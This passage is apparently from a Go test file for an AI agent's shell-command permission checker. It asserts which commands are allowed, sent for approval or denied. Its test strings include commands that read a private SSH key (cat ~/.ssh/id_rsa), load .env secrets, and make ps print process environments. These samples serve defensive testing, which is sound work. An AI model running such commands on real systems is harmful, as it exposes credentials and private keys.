		"x=PS_FORMAT; export $x=pid,environ; ps -e", "x=PS_PERSONALITY=bsd; env $x ps -ep 12", "timeout 5 env $(echo PS_PERSONALITY=bsd) ps -ep 12", "/usr/bin/env $(echo PS_PERSONALITY=bsd) ps -ep 12", "export $'\\x50S_PERSONALITY=bsd'; ps -ep 12"} {
		if plan := held.EvaluateShell(command); plan.Decision != agent.DecisionAsk || !strings.HasPrefix(plan.Reason, "may set a variable by which ps") {
			t.Errorf("%s: %s, %s", command, plan.Decision, plan.Reason)
		}
	}
	// What is worse than that is still named.
	for _, command := range []string{
		"export $(cat .env); ps -ef | grep node; cat ~/.ssh/id_rsa", "export $(cat .env); ps -ef | grep node; eval 'x=1'; cat ~/.ssh/id_rsa", "sh -c 'export $(cat .env); ps -ef'; cat ~/.ssh/id_rsa", "export PS_PERSONALITY=bsd; ps -ep 1; cat ~/.ssh/id_rsa",
	} {
		if plan := held.EvaluateShell(command); plan.Decision != agent.DecisionDeny || !strings.Contains(plan.Reason, "id_rsa") {
			t.Errorf("%s: %s, %s", command, plan.Decision, plan.Reason)
		}
	}
	for _, command := range []string{
		`export "PATH=$PWD/bin:$PATH"; ps aux | grep node`, `export "NODE_ENV=$MODE"; ps -ef`, `declare -x "FOO=$(date)"; ps aux`, `f() { local "pid=$1"; ps -p "$pid"; }; f 12`, "export $(grep -v '^#' .env | xargs); ps aux | grep node",
		"declare -p PS_FORMAT; ps aux", "export -n PS_FORMAT; ps aux", "typeset +x PS_FORMAT; ps -e", "declare -p $x; ps -ef", "export -f $x; ps -ef", "printf '%s' $; ps aux", ": ${pid:=12}; ps $pid", "echo $PS_FORMAT; ps -e", "grep -rn PS_FORMAT .; ps -e",
		"cat > x <<'EOF'\nexport PS_FORMAT=x\nEOF\nps -e", "timeout $T ps -ef",
		"go test -run PS_FORMAT ./...; ps aux | grep go", "find . -name x | xargs grep -n COMMAND_MODE; ps aux", "unset -v PS_FORMAT; ps aux", "COMMAND_MODE=unix2003 ./configure; ps aux", "sh -c 'echo ${COMMAND_MODE}'; ps aux",
		"msg='COMMAND_MODE=legacy'; git commit -m \"$msg\"; ps aux", "[[ -v PS_FORMAT ]] && echo x; ps aux",
		`trap "kill $pid" EXIT; ps -ef | grep server`, `set -- "$x"; ps -ef`, `read -p "$prompt" x; ps -ef`, "bash -c 'grep -rn PS_FORMAT .'; ps aux", "(( UNIX95 )) && ps aux", "typeset -px PS_FORMAT; ps aux", "builtin export -n PS_FORMAT; ps aux",
		"ps -e", "export CI=1; ps -e", "export LC_ALL=C; ps aux", "unset PS_FORMAT; ps -e", "export PS_FORMAT=pid,environ; echo hi", "PS_OUT=$(ps aux); echo \"$PS_OUT\"", `printf "%s\n" a; read "x"; ps -e`, "n=1; ps -p $n", "export NAME=x; ps aux | grep $NAME",
	} {
		if plan := held.EvaluateShell(command); plan.Decision != agent.DecisionAllow {
			t.Errorf("%s: %s, %s", command, plan.Decision, plan.Reason)
		}
	}
}
